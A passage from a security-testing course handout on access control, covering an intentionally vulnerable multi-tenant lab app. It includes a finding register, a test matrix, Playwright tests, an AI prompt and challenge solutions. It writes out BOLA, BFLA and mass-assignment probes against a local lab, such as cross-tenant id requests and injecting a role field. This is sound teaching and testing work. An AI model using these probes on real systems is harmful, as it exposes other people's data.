- **Green = 0 deviations** allows the merge; **one red cell** stops the build and leaves a JUnit report with the coordinates of the cell.
- **The same set run against the vulnerable mode** (the `vulnerable-demo.yml` workflow) is the proof that the tests actually detect the bugs. A suite that passes in both modes tests nothing.

## Chapter 8: Finding register, test matrix, AI co-pilot and recap ⚙️

::: info 🧠 Perspective
In Session 3, the register gathered the authentication findings into a single table, with a CVSS 4.0 vector for each. For authorisation, the register has an extra property: several findings share the **same cause** (the lack of a central decision point), but have different effects and different fixes. This chapter collects them, links them to the AC-01…AC-16 test matrix and gives you an AI prompt for generating the matrix for a new route.
:::

### 8.1 The Session 4 finding register

Three reports are complete above (FP-SEC-401, FP-SEC-402, FP-SEC-403); three of the others are the subject of the mission in 9.16. The scores are computed with the official logic of the FIRST CVSS 4.0 calculator.

| ID | Finding (vulnerable mode unless stated otherwise) | CVSS 4.0 vector | Score |
|---|---|---|---|
| FP-SEC-402 | BFLA: `GET /admin/users`, `POST /admin/export`, `DELETE /admin/users/:id` callable by any role, for all tenants | `AV:N/AC:L/AT:N/PR:L/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N` | **8.7 High** |
| FP-SEC-403 | Mass assignment on `PATCH /profile`: `role`, `tenantId`, `isVerified`, `creditLimit` | `AV:N/AC:L/AT:N/PR:L/UI:N/VC:H/VI:H/VA:N/SC:N/SI:N/SA:N` | **8.6 High** |
| FP-SEC-401 | BOLA on `GET /reports/:id` and `/reports/:id/comments` (sequential ids) | `AV:N/AC:L/AT:N/PR:L/UI:N/VC:H/VI:N/VA:N/SC:N/SI:N/SA:N` | **7.1 High** |
| FP-SEC-407 | A tenant's admin lists, exports and deletes users of another tenant | `AV:N/AC:L/AT:N/PR:H/UI:N/VC:L/VI:H/VA:H/SC:N/SI:N/SA:N` | **7.1 High** |
| FP-SEC-404 | BOLA on `GET /invoices/:uuid` (UUIDs, no tenant check) | `AV:N/AC:L/AT:P/PR:L/UI:N/VC:H/VI:N/VA:N/SC:N/SI:N/SA:N` | **6.0 Medium** |
| FP-SEC-405 | BOLA on `GET /orders/:id` (other tenant) and no owner check (same tenant) | `AV:N/AC:L/AT:N/PR:L/UI:N/VC:L/VI:N/VA:N/SC:N/SI:N/SA:N` | **5.3 Medium** |
| FP-SEC-406 | The `confidential` classification is not enforced: the viewer reads confidential reports | `AV:N/AC:L/AT:N/PR:L/UI:N/VC:L/VI:N/VA:N/SC:N/SI:N/SA:N` | **5.3 Medium** |
| FP-SEC-408 | The `GET /reports` list shows the viewer the title, period and amount of confidential reports. **Fixed in secure (lab v3), retest passed** | `AV:N/AC:L/AT:N/PR:L/UI:N/VC:L/VI:N/VA:N/SC:N/SI:N/SA:N` | **5.3 Medium** |

A few vector choices, explained:

- **FP-SEC-404** has `AT:P`: the attacker must obtain a valid UUID of another tenant (shared link, log, e-mail), a condition they do not control. Once the UUID is known, the impact is identical to FP-SEC-401. The lower score is correct, but it does not mean "less serious" for the customer whose invoice leaked.
- **FP-SEC-407** has `PR:H`: the attacker must be an administrator, even if only of their own tenant. It is a good example that a fixed BFLA (FP-SEC-402) does not automatically close the BOLA at admin level.
- **FP-SEC-405** and **FP-SEC-406** have `VC:L`: the exposed data is limited (one order, an internal report of one's own organisation for a user who already belongs to it). If the company's policy considers the board pack strictly secret, discuss `VC:H` (7.1) and document the decision.
- **FP-SEC-408** is the only finding in the register that went through a bug's entire life cycle during the course: its story is in the next section.

#### 🔁 FP-SEC-408 end to end: found → reported → fixed → retest passed

1. **Found.** While Session 4 was being written, the baseline (`s4_01`, section 1.6) showed that Vera's (viewer) list contains the confidential report `1043405`, although the detail answers her with `403`. The cause, in `lab/src/routes/reports.js`: the list filtered only by tenant, while the detail also applied the classification rule. It is exactly the defect in challenge 9.15.
2. **Reported.** The finding went into the register with the vector above (5.3 Medium) and with the regression test written **before** the fix, in `mission-tenant-hardening.spec.ts`. At that time the test was marked `test.fail(true, …)`, i.e. "finding open in secure mode too".
3. **Fixed.** In lab v3, the list and the detail use the same function, `canSeeClassification(user, r)` (`r.classification !== 'confidential' || hasRole(user, 'analyst')`), and `total` is computed after filtering. Vulnerable mode keeps the defect, so that it stays demonstrable.
4. **Retest passed.** The test no longer uses `test.fail` but `knownVulnerability(labMode, …)`: expected failure against VULNERABLE, green against SECURE. A second test checks that the fix does not over-filter: Alice (analyst) and the admin still see `1043405`.

The evidence from the CI transcripts (the same request, both modes):

```console
# vulnerable mode (:3000) – the defect remains
qa@finpulse-lab:~$ curl -s "http://localhost:3000/api/v1/reports" -H \
  "Authorization: Bearer $VERA" | grep -oE '"id":[0-9]+|"classification":"[a-z]+"' \
  | paste -d' ' - -
"id":1043401 "classification":"internal"
"id":1043403 "classification":"internal"
"id":1043405 "classification":"confidential"

# secure mode (:3001) – after the lab v3 fix
qa@finpulse-lab:~$ curl -s "http://localhost:3001/api/v1/reports" -H \
  "Authorization: Bearer $VERA" | grep -oE '"id":[0-9]+|"classification":"[a-z]+"' \
  | paste -d' ' - -
"id":1043401 "classification":"internal"
"id":1043403 "classification":"internal"
```

The two retest tests, from the mission file `tests/s4/mission-tenant-hardening.spec.ts`:

```typescript
test('a viewer does not see confidential reports in the LIST either (list = detail policy)', async ({ lab, request, labMode }) => {
  // FP-SEC-408 – found in S4, fixed in secure mode (lab v3), retest = this test; still present in vulnerable mode.
  knownVulnerability(labMode, 'FP-SEC-408 GET /reports lists confidential titles/amounts to a viewer');
  const r = await request.get('/api/v1/reports', { headers: await lab.as(USERS.vera) });
  expect(r.status()).toBe(200);
  const { items, total } = await r.json();
  expect(items.map((x: { classification: string }) => x.classification)).not.toContain('confidential');
  expect(items.map((x: { id: number }) => x.id)).not.toContain(IDS.reportAlphaConfidential);
  expect(total).toBe(items.length);
});

test('FP-SEC-408 retest: the fix does not over-filter (analyst/admin still list the confidential report)', async ({ lab, request }) => {
  for (const user of [USERS.alice, USERS.admin]) {
    const r = await request.get('/api/v1/reports', { headers: await lab.as(user) });
    expect(r.status()).toBe(200);
    const { items } = await r.json();
    expect(items.map((x: { id: number }) => x.id), user.email).toContain(IDS.reportAlphaConfidential);
  }
});
```

In CI, both tests pass against SECURE (the `security-gates` run https://github.com/gdatcu/qualiadept-security-testing-owasp/actions/runs/48085329083). Against VULNERABLE (the `vulnerable-demo` run https://github.com/gdatcu/qualiadept-security-testing-owasp/actions/runs/48085329363), the first shows as an expected failure and the second passes, because in vulnerable mode Alice's and the admin's lists contain the report anyway.

> 💡 Did you know? A finding is closed only by a retest that **stays** in the suite. If the test had been deleted after the fix, a refactoring that splits the list from the detail again would bring the bug back without anyone noticing. The "does not over-filter" test guards the other direction: a fix that also hides the report from analysts would be a functional bug.

### 8.2 The access control test matrix (WSTG)

| ID | Check | How you test | WSTG / ASVS 5.0 | Expected result | FinPulse vuln | FinPulse secure |
|---|---|---|---|---|---|---|
| AC-01 | The list is filtered by tenant | `GET /reports` as Alice and Bob | WSTG-ATHZ-02 · V8 | only the tenant's objects | ✓ | ✓ |
| AC-02 | BOLA on a sequential id | Alice → `1043402`, Bob → `1043401` | WSTG-ATHZ-04 · V8 | `404` | ✗ | ✓ |
| AC-03 | 404 identical to "non-existent" | foreign vs `9999999`: status, body, length, time | WSTG-ATHZ-04 | identical | ✗ | ✓ |
| AC-04 | Sub-resources inherit the rule | `GET`/`POST /reports/1043402/comments` | WSTG-ATHZ-04 | `404` | ✗ | ✓ |
| AC-05 | BOLA on a UUID (+ format variants) | invoice `b7e1d9a4-…`, in upper case | WSTG-ATHZ-04 | `404` | ✗ | ✓ |
| AC-06 | Orders: tenant and owner | Bob → `5001`; Vera → `5001` | WSTG-ATHZ-04, -02 | `404` / `403` | ✗ | ✓ |
| AC-07 | Classification enforced per role | Vera → `1043405` | WSTG-ATHZ-02 · V8 | `403` | ✗ | ✓ |
| AC-08 | The list applies the same rules as the detail | Vera's list, looking for `confidential` | WSTG-ATHZ-02 · V8 (8.2) | no confidential reports | ✗ | ✓ (FP-SEC-408 fixed in lab v3) |
| AC-09 | BFLA: listing users | Vera, Alice → `GET /admin/users` | WSTG-ATHZ-02, -03 · V8 | `403` | ✗ | ✓ |
| AC-10 | BFLA: the export | Alice → `POST /admin/export` | WSTG-ATHZ-02, -03 | `403`, no data | ✗ | ✓ |
| AC-11 | BFLA: deletion | Alice → `DELETE /admin/users/1003` | WSTG-ATHZ-03 | `403`, the user still exists | ✗ | ✓ |
| AC-12 | The admin is limited to their tenant | admin → `/admin/users`, `DELETE …/2001` | WSTG-ATHZ-04 · V8 | only `t-alpha`, `404` | ✗ | ✓ |
| AC-13 | The admin cannot delete themself | admin → `DELETE /admin/users/1002` | business rule | `400` | ✗ | ✓ |
| AC-14 | Mass assignment JSON | `PATCH /profile` with `role`, `tenantId`, `isVerified`, `creditLimit` | WSTG-ATHZ-03 · V8 (8.2.3) | `400 Field not allowed` | ✗ | ✓ |
| AC-15 | Mass assignment in other formats and unknown fields | `role=admin` form-urlencoded; `{"isAdmin":true}` | WSTG-ATHZ-03 | `400` | ✗ | ✓ |
| AC-16 | 401 without a token on every route | anonymous on the full matrix | WSTG-ATHN-04 | `401` | ✓ | ✓ |

![Fig. 15 — Session 4 coverage: matrix AC-01…AC-16 on both modes](/images/sessions/security-testing-owasp/sec_s4_en/fig15_s4_coverage.png)
<span class="image-caption">**Fig. 15** — Session 4 coverage: matrix AC-01…AC-16 on both modes:</span>

- **Two green rows in vulnerable mode** (AC-01 and AC-16) are exactly the "visible" controls: the correct list and authentication. They are also the ones a team usually checks, which is why the other bugs reach production.
- **AC-08 green in secure mode** is the result of the FP-SEC-408 fix in lab v3; in the first version of the lab the same cell was red, and the automated retest confirmed the change.
- **The takeaway:** an authorisation test matrix is not complete until it has at least one row for each family (object, function, property), for each channel (list, detail, sub-resource, export) and for each low role.

### 8.3 The session's automated suite, in short

| File | What it covers | Result on `secure` | Result on `vulnerable` |
|---|---|---|---|
| `security-tests/tests/s4/access-control.spec.ts` | 16 tests: AC-01…AC-14 (rules) | all pass | 14 expected failures (`knownVulnerability`) |
| `security-tests/tests/s4/authz-matrix.spec.ts` | 50 cells AZ-01…AZ-10 × 5 identities | all pass | 28 expected failures |
| `security-tests/tests/s4/mission-tenant-hardening.spec.ts` | 7 tests, the mission solution: AC-04, AC-05, AC-08 (FP-SEC-408 retest + "does not over-filter"), AC-15, malformed id | all 7 pass | 6 expected failures, 1 passes |
| `examples/s4/tools/authz_matrix.sh` (EN: `authz_matrix_en.sh`) | the same matrix in bash, exit code 0/1 | `deviations: 0 of 50 cells` | `deviations: 28 of 50 cells` |
| `examples/s4/postman/…postman_collection.json` | 19 requests + the data-driven matrix (30 rows) | all tests pass | the failures = the findings |

The Playwright results are those from GitHub Actions: `security-gates` https://github.com/gdatcu/qualiadept-security-testing-owasp/actions/runs/48085329083 (SECURE, 239/239 for the whole suite, 73/73 for S4) and `vulnerable-demo` https://github.com/gdatcu/qualiadept-security-testing-owasp/actions/runs/48085329363 (VULNERABLE: 48 expected failures for S4, 0 unexpected). The `authz_matrix.sh` results are the transcripts from https://github.com/gdatcu/qualiadept-security-testing-owasp/actions/runs/48085329303. The Postman collection does not run in CI; its cells are the same as the matrix cells.

### 8.4 The AI co-pilot for the authorisation matrix

::: info 🤖 AI co-pilot – prompt + guardrails
AI is very good at the mechanical part of authorisation: starting from a list of routes and roles, it generates the matrix, the equivalence classes, the field variants for mass assignment and the skeleton of the tests. It is dangerous when you give it real data (tokens, customer ids), when you let it decide the policy ("what a viewer **should** see") or when you accept field and option names without checking them.

**Prompt template:**

```text
You are a QA engineer specialised in access control (OWASP A01, API1/API3/API5:2023, ASVS 5.0 V8, WSTG-ATHZ).
The TEST application is multi-tenant (pool model, tenantId column). No real data, no tokens.
Roles: viewer < analyst < admin, each limited to its own tenant. Test identities: anonymous,
viewer A, analyst A, admin A, analyst B.
Routes (examples): GET /api/v1/reports/:id (classification internal|confidential), GET /api/v1/invoices/:uuid,
GET /api/v1/orders/:id (has an owner), PATCH /api/v1/profile (allowed: displayName, phone),
GET /api/v1/admin/users, POST /api/v1/admin/export, DELETE /api/v1/admin/users/:id.
Response policy: 401 no token; 400 malformed id; 404 object of another tenant (identical to non-existent);
403 same tenant, insufficient role; 400 "Field not allowed: <field>" for fields that are not allowed.
Task:
1. Build the identity × route × method matrix with the EXPECTED code in every cell, according to the policy above.
2. Mark the mandatory cells (other tenant, low roles on /admin, forbidden fields, anonymous).
3. Propose 10 mass-assignment variants (alternative names, nested objects, other body formats).
4. Propose id variants for each route (upper case, zeros, suffixes, another format), without inventing new routes.
5. Where the policy does not decide a case, write [TO BE DECIDED BY THE TEAM] instead of choosing a code yourself.
6. Do not assign severities; I compute them in the FIRST CVSS 4.0 calculator.
```

**Guardrails – what you do NOT take at face value:**

- **The AI does not decide the policy.** Whether a viewer may read a confidential report is a product decision, documented by the team. A model that "fills in" undecided cells with what seems logical gives you a wrong expected result, and your tests will then guard the wrong behaviour.
- **Real data:** never paste tokens, real customer ids, exports or production responses. For examples, use the lab's ids (`1043401`, `b7e1d9a4-…`).
- **Invented routes and fields:** the model may propose routes (`/api/v1/tenants/:id`) or fields (`isSuperAdmin`) that do not exist in your application. As variants to try they are useful; as the application's "inventory", they are not. The inventory comes from OpenAPI, the bundle and the traffic (4.2).
- **Framework options:** check in the official documentation every option name proposed for the fix (`.strict()`, `extra='forbid'`, `permit(...)`), for the version the team uses.
- **"UUIDs solve BOLA"**, "a `403` is always more correct than a `404`", "if the button is hidden it's fine": three claims an AI assistant may repeat from weak sources. Correct them with Chapters 3 and 4.
:::

### 8.5 Recap sheet

| Topic | Remember | Quick check |
|---|---|---|
| AuthN vs AuthZ | Authenticated ≠ authorised; tenant and role come from the verified identity, the id comes from the client | Fig. 1 |
| Multi-tenant | Pool = one `WHERE tenantId` on every query; the test with two accounts from two tenants | `s4_01_baseline` |
| BOLA (API1) | Foreign id → `404`; also on sub-resources, exports, search; in both directions | Alice → `1043402` |
| UUID | An identifier, not a secret: changes the cost of the attack, not the need for the check | invoice `b7e1d9a4-…` |
| 404 vs 403 | 404 = other tenant or non-existent (identical); 403 = same tenant, low role; tenant checked before role | status + body + length + time |
| BFLA (API5) | Privileged functions are checked on the server, on the whole prefix; the retest is done through the API with the low role | Vera → `/admin/users` |
| Mass assignment (API3) | Input and output allowlists; re-read and re-login for the impact | `PATCH /profile {"role":"admin"}` |
| Design | Equivalence classes + pairwise + risk must-haves | Fig. 11 |
| Automation | Generated matrix, `knownVulnerability`, `lab.reset()` per test, CI gate with 0 deviations | `authz_matrix.sh` |
| OWASP | A01:2021 = A01:2025 Broken Access Control (includes SSRF in 2025) | classification in reports |

## Hands-On In-Browser FinPulse Labs 🛡️

::: tip ⚡ Instant Practice (No Docker Required)
Switch between **Alice (Alpha)**, **Vera (Viewer)**, **Admin**, and **Bob (Beta)** directly in your browser to test cross-tenant BOLA, vertical BFLA, and mass assignment across **Vulnerable (`:3000`)** and **Secure (`:3001`)** modes.
:::

<SecurityLab id="sec-lab-s4-bola" />

<SecurityLab id="sec-lab-s4-bfla" />

<SecurityLab id="sec-lab-s4-mass-assign" />

## Chapter 9: Interactive challenges and the practical mission 🎮

::: info 🧠 Perspective
The **15 challenges** below are the ones on the Session 4 page of the QualiAdept LMS (the `<InteractiveChallenge>` component), in progressive order: Easy (4) → Medium (8) → Advanced (3). Each one shows its LMS ID, type, tag and the handout chapter it refers to. You choose the answer, press **Check** and get the explanation right away. Your progress is saved by the challenge **ID**. Try each challenge before reading the solution in the Appendix: most of them have a plausible distractor, built from the mistakes testers make most often when they start.
:::

> 💡 Did you know? The LMS component shows the explanation and the correct option even after a wrong answer. Read the explanation to the end; don't stop at the green colour: the "Solved" badge shows you ticked the challenge, not that you understood it.

### 9.1 Spot the Multi-Tenant Isolation Breach (BOLA / IDOR)

<InteractiveChallenge id="sec-s4-1" />

### 9.2 Confirming a BFLA (Admin Endpoint) Fix

<InteractiveChallenge id="sec-s4-3" />

### 9.3 Where Do You Find "Hidden" Admin Functions?

<InteractiveChallenge id="sec-s4-11" />

### 9.4 Testing Mass Assignment on `PATCH /api/v1/profile`

<InteractiveChallenge id="sec-s4-2" />

### 9.5 RBAC Matrix for `DELETE /api/v1/admin/users/:id`

<InteractiveChallenge id="sec-s4-6" />

### 9.6 Code Review: Where Is the Tenant Check Missing?

<InteractiveChallenge id="sec-s4-4" />

### 9.7 The Cross-Tenant BOLA Test, in Order

<InteractiveChallenge id="sec-s4-13" />

### 9.8 "Invoices Use UUIDs, so BOLA Is Impossible"

<InteractiveChallenge id="sec-s4-15" />

### 9.9 What Response Does Bob Get for Alice's Report?

<InteractiveChallenge id="sec-s4-5" />

### 9.10 What Does the Viewer Get on the Confidential Report?

<InteractiveChallenge id="sec-s4-8" />

### 9.11 The Profile Mass-Assignment Test, in Order

<InteractiveChallenge id="sec-s4-7" />

### 9.12 How Many Rows Cover All Pairs?

<InteractiveChallenge id="sec-s4-9" />

### 9.13 Which Cells Are Never Removed from the Matrix?

<InteractiveChallenge id="sec-s4-12" />

### 9.14 Org Alpha's Admin Deletes an Org Beta User

<InteractiveChallenge id="sec-s4-10" />

### 9.15 The List That Applies Different Rules from the Detail

<InteractiveChallenge id="sec-s4-14" />

### 9.16 Practical mission: "Tenant hardening" before the first enterprise customer

FinPulse is signing its first contract with a bank, and the customer's security team asks for evidence that their data cannot be seen by other customers. You are asked for the sign-off on the authorisation area. You work **only** against the local lab, in both modes.

1. Run the AC-01…AC-16 matrix against `http://localhost:3000` and `http://localhost:3001` and fill in the result columns with your evidence (the exact request, the status, the relevant body).
2. Write the complete reports (in the QualiAdept format) for **three** findings from the 8.1 register that have no complete report in the handout: FP-SEC-404, FP-SEC-407 and FP-SEC-408. Compute the scores in the FIRST calculator and explain every vector value that is not obvious.
3. Write the Playwright tests in `tests/s4/mission-tenant-hardening.spec.ts` (under `security-tests/`) for: the comments of a report in another tenant (read **and** write), mass assignment through `application/x-www-form-urlencoded`, an unknown field (`isAdmin`), Org Beta's UUID in upper case, a malformed id (`1043402abc`) and FP-SEC-408 (Vera's list without confidential reports, plus a test that checks that Alice and the admin still see the report). The tests mark the expected failure **only** in the `vulnerable` project (`knownVulnerability(labMode, …)`), with the finding's id in the message.
4. FP-SEC-408 is fixed in lab v3 (8.1). Describe, in three lines, the fix you would have proposed (where, which filter, what happens to the list's `total` field), then compare it with the one applied in `lab/src/routes/reports.js` and write the report's "Retest" section, with the evidence from both modes.
5. **Bonus:** add two new rows to `authz_matrix.sh` (for example `POST /api/v1/reports/1043402/comments` and `GET /api/v1/invoices/B7E1D9A4-…`) with the expected results for all five identities, and run the script against both modes.

**Mission acceptance criteria:**

- every row of the matrix has evidence from both modes, and the differences are explained (why AC-01 and AC-16 pass in vulnerable mode, why AC-08 now passes in secure mode);
- the reports have the OWASP 2021 **and** 2025 classification, API Top 10 2023, CWE, WSTG, ASVS, a complete CVSS 4.0 vector and a concrete remediation recommendation (the place in the code, not just "add a check");
- the tests run in the `secure` project (all pass, including the FP-SEC-408 retest) and in `vulnerable` (the security tests show as expected failures; the "does not over-filter" test passes in both modes); no test is marked `skip`;
- no request outside the local lab; no full data export "as evidence": a single foreign object is enough.

## Bonus Chapter: Three real access-control incidents 📰

::: info 🧠 Perspective
The three incidents below cover, in turn, the three families of the session: an **incrementable id** with no check at all (First American), an **extra field** accepted by a form (GitHub, 2012) and an **IDOR** on an internal API, combined with a default password (McHire). In all three, authentication was either missing or trivial, and authorisation was missing exactly at the object or property level.
:::

### B.1 First American Financial (2019): 885 million documents one number away

On 24 May 2019, journalist **Brian Krebs** (KrebsOnSecurity) revealed that the website of the US title insurance company **First American Financial Corp.** exposed approximately **885 million documents** related to real estate transactions, some dating back to 2003: bank account numbers and statements, mortgage and tax records, Social Security numbers (SSNs), wire transfer receipts and images of driver's licences. The problem had been reported to him by real estate developer **Ben Shoval**. The mechanism was exactly the one from Chapter 2: a customer received a link to their own document, the link contained a **document number**, and changing the digits displayed other customers' documents, **without any authentication**. The company disabled access after the publication. In June 2021, the **SEC** fined First American **USD 487,616** for disclosure-control failures: the internal security team had identified the vulnerability months earlier, during an internal security test, but had not remediated it in line with the company's policies, and the executives who signed the public statements had not been informed. The New York State financial regulator (**NYDFS**) filed charges in July 2020, the first case under its cybersecurity regulation (23 NYCRR Part 500), closed in November 2023 with a settlement and a **USD 1 million** penalty.

**The lesson for QA:** the vulnerability had been **found** internally and had not been **fixed**. A finding without a retest, a deadline and an owner is just a document. The reports in this course have a "Retest" field precisely for this reason, and the automated matrix from Chapter 7 turns the retest into a permanent check. The test that would have caught the bug is AC-02 with a single account (or even without one).

![Photo 5 — The entrance to the First American headquarters complex in Santa Ana, California](/images/sessions/security-testing-owasp/photos/sec_s4_firstamerican.jpg)
<span class="image-caption">**Photo 5** — The entrance to the First American headquarters complex in Santa Ana, California (2007). One of the largest leaks of financial documents in the US needed no malware, no stolen passwords and no sophisticated attack: just a number changed in a URL. Source: Coolcaesar (English Wikipedia), Wikimedia Commons, licence CC BY-SA 3.0 (https://commons.wikimedia.org/wiki/File:First_American_Corporation_headquarters.jpg).</span>

### B.2 GitHub and Ruby on Rails (2012): one extra field and a commit in someone else's repository

In early March 2012, developer **Egor Homakov** opened a discussion in the **rails/rails** repository about the *mass assignment* risk in the framework's default configuration: Active Record models accepted, by default, any attribute received in the request, and the protection (`attr_accessible`) depended on each team's discipline. The discussion did not convince. On **4 March 2012**, as a demonstration, he exploited exactly this problem on **GitHub**, an application built with Rails: the form for updating an **SSH public key** accepted an extra field that determined who the key belonged to, so Homakov associated his key with the **rails** organisation and was able to push a commit directly into the official repository. GitHub confirmed the incident the same day on its blog, fixed the form, temporarily suspended his account (reinstated after an investigation) and later published a responsible disclosure policy. In Rails, the effect was quick: version 3.2.3 (March 2012) generated new applications with `config.active_record.whitelist_attributes = true`, and Rails 4 (2013) introduced **strong parameters** (`params.require(:user).permit(:name)`), i.e. exactly the allowlist from Chapter 5.

**The lesson for QA:** the bug was not in GitHub's "own" code, but in the framework's **default** behaviour. When you test an application built on a framework with automatic binding (Rails, Spring, ASP.NET, Laravel, NestJS), test AC-14 is mandatory for **every** write form, not just the profile. And the field that opens the door is not always `role`: here it was the identifier of a key's owner.

### B.3 McHire / Paradox.ai (2025): the password "123456" and an id decremented by one

At the end of June 2025, researchers **Ian Carroll** and **Sam Curry** looked at **McHire**, the recruitment platform used by most McDonald's franchisees, where candidates chat with a conversational assistant called "Olivia", built by **Paradox.ai**. Within a few hours they found two problems. The first: the administration interface for restaurants accepted, for a Paradox test account, the default credentials **`123456` / `123456`** (an A07 problem, Session 3). The second, more serious: an internal API, `PUT /api/lead/cem-xhr`, took the **`lead_id`** of a conversation and returned the candidate's data **without checking** that it belonged to the restaurant of the authenticated account. The id of their test conversation was around **64,185,742**; decrementing it by one, they received another candidate's data: name, e-mail, phone, address, application history and a token that allowed logging into the candidate's interface. According to their estimate, based on the range of the ids, the data of more than **64 million** applications was exposed. They reported the problem on **30 June 2025**; the credentials were disabled the same evening, and Paradox.ai confirmed the fix on **1 July 2025**.

**The lesson for QA:** these are two chained defects from two different sessions: a default password on a forgotten account (A07) and an IDOR on a sequential id (A01). Either of them alone would have been less serious. Test AC-02 with an account from a test "tenant" (restaurant), on a neighbouring id, would have found the second defect; the inventory of test accounts and default credentials (Session 3) would have found the first. And a note about channels: the API was "internal", used only by the administration interface, so nobody had thought of testing it as an attack surface.

![Photo 6 — The sign of a McDonald's restaurant in Montrose, Colorado](/images/sessions/security-testing-owasp/photos/sec_s4_mcdonalds.jpg)
<span class="image-caption">**Photo 6** — The sign of a McDonald's restaurant in Montrose, Colorado (2022), with a "Help Wanted" notice. For millions of applicants, the first interaction with the employer was a conversation with a chatbot; their data was protected by an authorisation check that was missing on a single API. Source: Tony Webster, Wikimedia Commons, licence CC BY-SA 2.0 (https://commons.wikimedia.org/wiki/File:McDonald%27s_Restaurant_-_Single_Golden_Arch_Sign_(52689334105).jpg).</span>

::: info 🧪 Reflection exercise
For each of the three incidents, name the row of the AC-01…AC-16 matrix that would have detected it and the minimum identity you would have needed (anonymous, your own account, an account from another tenant). Which of them could have been caught most easily by an automated test in CI, and which needed information the test does not have in advance?
:::

## Appendix: Solutions and hints

### Solutions to the interactive challenges (Chapter 9)

#### Challenge 9.1 – Spot the Multi-Tenant Isolation Breach (BOLA / IDOR) (`sec-s4-1`)

**Correct answer:** Line 2: `GET /api/v1/reports/1043402  [Bearer alice]  → 200 OK  {"tenantId":"t-beta","tenantName":"Org Beta SA","classification":"confidential",…}`

**Explanation:** Line 2: Alice's token (`t-alpha`) gets `200 OK` with Org Beta's (`t-beta`) confidential report. That is cross-tenant BOLA/IDOR (A01:2021 / A01:2025, API1:2023, CWE-639, WSTG-ATHZ-04). Line 1 is legitimate same-tenant access (Alice is the owner). Line 3 (`404`, identical to a non-existent id) shows the check works for report 1043404, so the bug is the inconsistency between resources. Line 4 is a public lab route, acceptable. Fix: every query filters by the `tenantId` read from the verified identity (from the database, by `sub`), never from the request.

#### Challenge 9.2 – Confirming a BFLA (Admin Endpoint) Fix (`sec-s4-3`)

**Correct answer:** C) No – replay the request directly (curl/Postman) with the `viewer` token and expect `403`.

**Explanation:** C – correct: the retest is a direct API call with the `viewer` token and it must get `403 Forbidden` from the server (API5:2023 BFLA, WSTG-ATHZ-02). Only then is the bug closed and the test added to the regression suite. A and B – wrong: a hidden button or a Vue Router redirect are UI only, and the direct HTTP request still works. D – wrong: the HTTP method is not an authorisation mechanism.

#### Challenge 9.3 – Where Do You Find "Hidden" Admin Functions? (`sec-s4-11`)

**Correct answer:** A + B + C

**Explanation:** A – correct: the spec and collections are the most efficient source of routes. B – correct: the UI hides the button, but the bundle still contains the URL. C – correct: you replay exactly the admin's requests with a low role. Also try other methods on the same route (`GET` protected, `DELETE` unchecked), old versions (`/api/v0/admin/users`) and path variants (`/api/v1//admin/users`). D – wrong: AI can invent routes, and an invented route is not a bug. Verify in the spec, the code or DevTools. E – wrong: the customer's production is outside the rules of engagement, and a scanner is no substitute for an inventory.

#### Challenge 9.4 – Testing Mass Assignment on `PATCH /api/v1/profile` (`sec-s4-2`)

**Correct answer:** A) The server accepts only the allowlisted fields (`displayName`, `phone`) and answers `400` to anything else.

**Explanation:** A – correct: a server-side DTO/allowlist (e.g. a zod `.strict()` schema with `displayName` 1–80 chars and `phone`) rejects any extra field with `400 {"error":"bad_request","message":"Field not allowed: role"}`, exactly like secure FinPulse (API3:2023, CWE-915). Then confirm with `GET /api/v1/profile` that nothing changed. B – wrong: that IS the vulnerability (`Object.assign(user, req.body)`). C – wrong: a hidden UI field can still be sent from Postman/curl. D – wrong: a log warning blocks nothing and the role is saved.

#### Challenge 9.5 – RBAC Matrix for `DELETE /api/v1/admin/users/:id` (`sec-s4-6`)

**Correct answer:** A + B + C

**Explanation:** A and B – BFLA bugs (API5:2023): `viewer` and `analyst` roles may not call admin functions, so the server must respond `403`. C – bug: an admin only has rights inside their own tenant. Deleting an Org Beta user is cross-tenant BOLA, even for an admin, and the correct response is `404`/`403`. D – correct behaviour: admin, same tenant (also check the audit-log entry, `sec-s1-4`). E – correct behaviour: `401` without authentication. The full matrix goes into the regression suite (S8).

#### Challenge 9.6 – Code Review: Where Is the Tenant Check Missing? (`sec-s4-4`)

**Correct answer:** Line 3: `const report = await db.get('SELECT * FROM reports WHERE id = ?', [id]);`

**Explanation:** Line 3: the query looks the report up by `id` only, not by the user's tenant, so `tenantA_user` (Alice) gets Org Beta's report `1043402` and Bob gets Org Alpha's `1043401`. Fix: `SELECT … WHERE id = ? AND tenantId = ?` with `[id, req.user.tid]` (tenant from the verified token), and if nothing is found respond `404`, just like a non-existent ID. Line 1 has authentication (`requireAuth`), but authentication is not authorisation. Line 2 validates the ID type, which is fine. Lines 4–5 are fine once the query is scoped (line 5 is still worth an over-fetching check, S7).

#### Challenge 9.7 – The Cross-Tenant BOLA Test, in Order (`sec-s4-13`)

**Correct answer:**

1. Fill in the identity table: alias, numeric id, tenant, role, own objects (Alice 1001 → 1043401; Bob 2001 → 1043402)
2. Baseline: Alice requests her own report 1043401 → `200`, and you note the response size and fields
3. Legitimately obtain a real Org Beta id with Bob's test account (his report list → 1043402)
4. With Alice's token request `GET /api/v1/reports/1043402` and save the status and body
5. Compare: in `secure` you expect a `404` identical to the one for a non-existent id (e.g. 9999999), and any `200` with Org Beta data is BOLA, reported with both responses

**Explanation:** The order from 1.6 and 2.2: (1) the identity table before any authorisation test, (2) the baseline on your own object, (3) a REAL id from the other tenant, obtained legitimately with your own test account (not by guessing on real systems), (4) the cross-tenant request, (5) comparing status + body with a non-existent id. A `404` whose size or message differs from the non-existent-id one is still an oracle. One foreign object is enough as evidence: you don't export data as "proof".

#### Challenge 9.8 – "Invoices Use UUIDs, so BOLA Is Impossible" (`sec-s4-15`)

**Correct answer:** D) False: UUIDs travel (links, logs, exports). Test with a real Org Beta UUID and expect `404`.

**Explanation:** D – correct (3.1): a UUID makes guessing impractical but doesn't prevent the use of a UUID that reached someone else. Access control stays the same: the server checks the tenant on every request. In vulnerable mode Alice reads Org Beta's invoice `b7e1d9a4-6c3f-4f2b-8e5a-0a9c3d7e2f11` with `200` (FP-SEC-404, `AT:P`: the attacker must obtain a valid UUID). A – wrong: an identifier is not an access secret. B – wrong: the generator doesn't change the fact that UUIDs travel. C – wrong: not being sequential doesn't replace the tenant check. E – wrong: 122 bits can't be brute-forced, and the real risk is leakage, not guessing. Extra test: the same UUID in upper case.

#### Challenge 9.9 – What Response Does Bob Get for Alice's Report? (`sec-s4-5`)

**Correct answer:** C) `404 Not Found`, identical to the response for a non-existent id

